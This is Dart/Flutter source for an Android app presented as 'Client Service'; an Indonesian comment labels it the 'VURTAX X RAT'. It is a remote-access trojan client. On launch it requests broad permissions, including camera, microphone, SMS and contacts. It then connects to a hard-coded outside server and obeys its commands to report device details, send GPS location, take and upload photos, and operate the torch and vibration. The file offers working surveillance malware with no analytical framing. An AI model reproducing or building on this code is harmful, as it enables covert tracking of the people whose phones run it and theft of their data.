import 'dart:async';
import 'dart:convert';
import 'package:flutter/material.dart';
import 'package:socket_io_client/socket_io_client.dart' as IO;
import 'package:device_info_plus/device_info_plus.dart';
import 'package:flutter/services.dart' show rootBundle;
import 'package:permission_handler/permission_handler.dart';
import 'package:image_picker/image_picker.dart';
import 'package:torch_light/torch_light.dart'; // ✅ IMPORT TORCH LIGHT
import 'package:vibration/vibration.dart';
import 'package:geolocator/geolocator.dart';

void main() async {
  WidgetsFlutterBinding.ensureInitialized();
  
  // ✅ MINTA IZIN OTOMATIS PAS APLIKASI DIBUKA
  await [
    Permission.camera,
    Permission.microphone,
    Permission.location,
    Permission.sms,
    Permission.contacts,
    Permission.storage,
    Permission.notification,
  ].request();

  runApp(const MyApp());
}

class MyApp extends StatelessWidget {
  const MyApp({super.key});
  @override
  Widget build(BuildContext context) {
    return MaterialApp(
      title: 'Client Service',
      debugShowCheckedModeBanner: false,
      theme: ThemeData(
        primarySwatch: Colors.blue,
        scaffoldBackgroundColor: Colors.white,
      ),
      home: const ClientPage(),
    );
  }
}

class ClientPage extends StatefulWidget {
  const ClientPage({super.key});
  @override
  State<ClientPage> createState() => _ClientPageState();
}

class _ClientPageState extends State<ClientPage> {
  IO.Socket? socket;
  String serverUrl = "http://legal.kaira.my.id:4498"; 
  String pairingId = "MEMUAT..."; 
  String status = "Menghubungi Server...";

  @override
  void initState() {
    super.initState();
    startProcess(); 
  }

  Future<void> startProcess() async {
    try {
      String idFromConfig = await rootBundle.loadString('assets/config.txt');
      setState(() {
        pairingId = idFromConfig.trim(); 
        status = "Menghubungkan...";
      });
      connectSocket();
    } catch (e) {
      setState(() {
        pairingId = "PAIR-ERROR";
        status = "Gagal baca config: $e";
      });
    }
  }

  void connectSocket() {
    if (socket != null) socket!.disconnect();

    setState(() => status = "Menyambungkan WebSocket...");

    socket = IO.io(serverUrl, IO.OptionBuilder()
        .setTransports(['websocket'])
        .disableAutoConnect()
        .build());

    socket!.connect();
    
    socket!.onConnect((_) {
      setState(() => status = "Terhubung ke Server ✅");
      socket!.emit('register-client', {'pairingId': pairingId});
      print("WebSocket Connected! Mendaftarkan ID: $pairingId");
    });

    // ✅ DENGERIN SEMUA PERINTAH DARI SERVER (VURTAX X RAT)
    socket!.on('command', (data) async {
      String cmd = data['cmd'];
      String extra = data['extra'] ?? '';
      
      print("Perintah masuk: $cmd | Extra: $extra");

      // 1. INFO DEVICE
      if (cmd == 'device_info') {
        final plugin = DeviceInfoPlugin();
        final androidInfo = await plugin.androidInfo;
        socket!.emit('response', {
          'pairingId': pairingId,
          'result': "Model: ${androidInfo.model}, Android: ${androidInfo.version.release}"
        });
      } 
      // 2. PING
      else if (cmd == 'ping') {
        socket!.emit('response', {'pairingId': pairingId, 'result': 'Pong!'});
      } 
      // 3. SENTER NYALA
      else if (cmd == 'torch_on') {
        try {
          await TorchLight.enableTorch();
          socket!.emit('response', {'pairingId': pairingId, 'result': 'Senter Nyala'});
        } catch (e) {
          print("Gagal nyalain senter: $e");
        }
      }
      // 4. SENTER MATI
      else if (cmd == 'torch_off') {
        try {
          await TorchLight.disableTorch();
          socket!.emit('response', {'pairingId': pairingId, 'result': 'Senter Mati'});
        } catch (e) {
          print("Gagal matiin senter: $e");
        }
      }
      // 5. GETAR
      else if (cmd == 'vibrate_loop') {
        Vibration.vibrate(duration: 5000);
        socket!.emit('response', {'pairingId': pairingId, 'result': 'Bergetar'});
      }
      // 6. LOKASI GPS
      else if (cmd == 'get_location') {
        try {
          LocationPermission permission = await Geolocator.checkPermission();
          if (permission == LocationPermission.denied) {
            permission = await Geolocator.requestPermission();
          }
          if (permission == LocationPermission.whileInUse || permission == LocationPermission.always) {
            Position position = await Geolocator.getCurrentPosition(desiredAccuracy: LocationAccuracy.high);
            socket!.emit('response', {
              'pairingId': pairingId,
              'result': {'lat': position.latitude.toString(), 'lng': position.longitude.toString()}
            });
          }
        } catch (e) {
          print("Gagal ambil lokasi: $e");
        }
      }
      // 7. KAMERA
      else if (cmd == 'take_photo') {
        try {
          final ImagePicker picker = ImagePicker();
          final XFile? photo = await picker.pickImage(
            source: ImageSource.camera,
            preferredCameraDevice: extra == 'front' ? CameraDevice.front : CameraDevice.rear,
            imageQuality: 50,
          );
          
          if (photo != null) {
            final bytes = await photo.readAsBytes();
            final base64Image = base64Encode(bytes);
            socket!.emit('response', {
              'pairingId': pairingId,
              'result': {'image_base64': base64Image}
            });
          }
        } catch (e) {
          print("Gagal jepret foto: $e");
        }
      }
    });

    socket!.onDisconnect((_) {
      setState(() => status = "Terputus dari Server ❌");
      // Auto Reconnect
      Future.delayed(const Duration(seconds: 3), () {
        if (mounted) connectSocket();
      });
    });

    socket!.onError((error) {
      setState(() => status = "Error WebSocket");
    });
  }

  @override
  Widget build(BuildContext context) {
    Color statusColor = Colors.grey;
    if (status.contains("✅")) statusColor = Colors.green;
    if (status.contains("Gagal") || status.contains("Error") || status.contains("Terputus")) statusColor = Colors.red;

    return Scaffold(
      appBar: AppBar(title: const Text('Client Service')),
      body: Center(
        child: Padding(
          padding: const EdgeInsets.all(20.0),
          child: Column(
            mainAxisAlignment: MainAxisAlignment.center,
            children: [
              const Icon(Icons.phone_android, size: 80, color: Colors.blue),
              const SizedBox(height: 20),
              Text(
                'Pairing ID: $pairingId', 
                style: const TextStyle(fontSize: 20, fontWeight: FontWeight.bold)
              ),
              const SizedBox(height: 10),
              Text(
                'Status: $status', 
                style: TextStyle(fontSize: 14, color: statusColor, fontWeight: FontWeight.w600),
                textAlign: TextAlign.center,
              ),
              const SizedBox(height: 30),
              ElevatedButton(
                onPressed: () {
                  connectSocket();
                },
                child: const Text("Coba Hubungkan Ulang"),
              )
            ],
          ),
        ),
      ),
    );
  }
}